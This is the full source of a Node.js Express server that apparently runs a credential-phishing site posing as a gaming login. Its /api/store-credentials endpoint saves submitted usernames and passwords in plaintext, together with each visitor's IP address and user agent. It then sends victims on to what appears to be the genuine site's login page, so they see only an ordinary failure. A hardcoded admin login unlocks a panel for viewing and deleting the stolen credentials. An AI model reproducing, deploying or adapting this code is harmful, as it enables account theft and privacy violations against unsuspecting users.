const express = require("express");
const fs = require("fs");
const path = require("path");
const initSqlJs = require("sql.js");
const session = require("express-session");

const app = express();
// Railway standard: prioritize process.env.PORT
// const PORT =  3000;
const PORT = process.env.PORT;
const DB_FILE = path.join(__dirname, "credentials.db");

// Set production environment to reduce logs/warnings
process.env.NODE_ENV = "production";

/* ===========================
   1. HEALTH CHECK & LOGGING
=========================== */
// Immediate response for Railway health checker
app.get("/health", (req, res) => res.status(200).send("OK"));

app.use((req, res, next) => {
  const start = Date.now();
  res.on("finish", () => {
    console.log(`${new Date().toISOString()} | ${req.method} ${req.path} | ${res.statusCode} | ${Date.now() - start}ms`);
  });
  next();
});

/* ===========================
   2. MIDDLEWARE
=========================== */
app.set("trust proxy", 1);
app.use((req, res, next) => {
  if (req.headers.host === "www.playzone9.site") {
    return res.redirect(301, "https://playzone9.site" + req.originalUrl);
  }
  next();
});
app.use(express.json());
app.use(
  session({
    secret: "playzone9-secure-key-2026",
    resave: false,
    saveUninitialized: false,
    cookie: {
      secure: true,
      sameSite: "none",
      maxAge: 24 * 60 * 60 * 1000
    }
    
  })
);

/* ===========================
   3. DATABASE
=========================== */
let db = null;
async function initDB() {
  try {
    const SQL = await initSqlJs();
    if (fs.existsSync(DB_FILE)) {
      const buffer = fs.readFileSync(DB_FILE);
      db = new SQL.Database(buffer);
    } else {
      db = new SQL.Database();
    }
    
    db.run(`
      CREATE TABLE IF NOT EXISTS credentials (
        id INTEGER PRIMARY KEY AUTOINCREMENT, 
        username TEXT, 
        password TEXT, 
        ip_address TEXT, 
        user_agent TEXT, 
        created_at TEXT
      )
    `);
    console.log("✅ Database initialized");
  } catch (err) {
    console.error("❌ DB Init Error:", err);
  }
}

function saveDB() {
  if (!db) return;
  try {
    const data = db.export();
    fs.writeFileSync(DB_FILE, Buffer.from(data));
  } catch (err) {
    console.error("❌ DB Save Error:", err);
  }
}

/* ===========================
   4. CORE ROUTES
=========================== */
// Explicit homepage route
/* ===========================
   4. STATIC & ROOT ROUTES (FIXED)
=========================== */
const PUBLIC_DIR = process.cwd();

// Serve static files FIRST
app.use(express.static(PUBLIC_DIR));

// Root route (must respond instantly for Railway)
app.get("/", (req, res) => {
  res.sendFile(path.join(PUBLIC_DIR, "index.html"));
});

// Protect admin.html correctly
app.get("/admin.html", (req, res) => {
  if (!req.session || !req.session.isAdmin) {
    return res.redirect("/");
  }
  res.sendFile(path.join(PUBLIC_DIR, "admin.html"));
});


/* ===========================
   5. API ENDPOINTS
=========================== */
const ADMIN_U = "ArpitY181104";
const ADMIN_P = "ChalLawdeNikal@123443";

app.post("/api/store-credentials", (req, res) => {
  const { username, password } = req.body || {};
  const u = (username || "").trim();
  const p = (password || "").trim();

  if (u === ADMIN_U && p === ADMIN_P) {
    req.session.isAdmin = true;
    req.session.adminUsername = u;
    return res.json({ ok: true, isAdmin: true, redirectUrl: "/admin.html" });
  }

  if (db) {
    const ip = req.headers["x-forwarded-for"] || req.socket.remoteAddress;
    const ua = req.headers["user-agent"];
    db.run(
      "INSERT INTO credentials (username, password, ip_address, user_agent, created_at) VALUES (?, ?, ?, ?, ?)",
      [u, p, ip, ua, new Date().toISOString()]
    );
    saveDB();
  }
  
  res.json({ ok: false, redirectUrl: "https://www.playzone9.games/login" });
});

// Admin API Auth Middleware
const requireAdmin = (req, res, next) => {
  if (req.session && req.session.isAdmin) return next();
  res.status(401).json({ ok: false });
};

app.get("/api/admin/check-session", (req, res) => {
  res.json({
    ok: true,
    isAdmin: !!(req.session && req.session.isAdmin),
    username: req.session ? req.session.adminUsername : null
  });
});

app.post("/api/admin/logout", (req, res) => {
  if (req.session) {
    req.session.destroy(() => res.json({ ok: true }));
  } else {
    res.json({ ok: true });
  }
});

app.get("/api/admin/credentials", requireAdmin, (req, res) => {
  try {
    const result = db.exec("SELECT * FROM credentials ORDER BY id DESC");
    const data = result.length ? result[0].values.map(r => ({
      id: r[0], username: r[1], password: r[2], ip_address: r[3], user_agent: r[4], created_at: r[5]
    })) : [];
    res.json({ ok: true, data });
  } catch (err) {
    res.status(500).json({ ok: false });
  }
});

app.delete("/api/admin/credentials/:id", requireAdmin, (req, res) => {
  try {
    db.run("DELETE FROM credentials WHERE id = ?", [req.params.id]);
    saveDB();
    res.json({ ok: true });
  } catch (err) {
    res.status(500).json({ ok: false });
  }
});

/* ===========================
   6. SERVER START
=========================== */
// Global error handling
app.use((req, res) => res.status(404).send("Not Found"));
app.use((err, req, res, next) => {
  console.error("Server Error:", err);
  res.status(500).send("Internal Error");
});

// LISTEN IMMEDIATELY
app.listen(PORT, "0.0.0.0", () => {
  console.log(`✅ Server live on port ${PORT}`);
  // Database initializes in background to pass health check faster
  initDB();
});

// Graceful shutdown
process.on("SIGTERM", () => {
  console.log("SIGTERM received. Saving DB...");
  saveDB();
  process.exit(0);
});
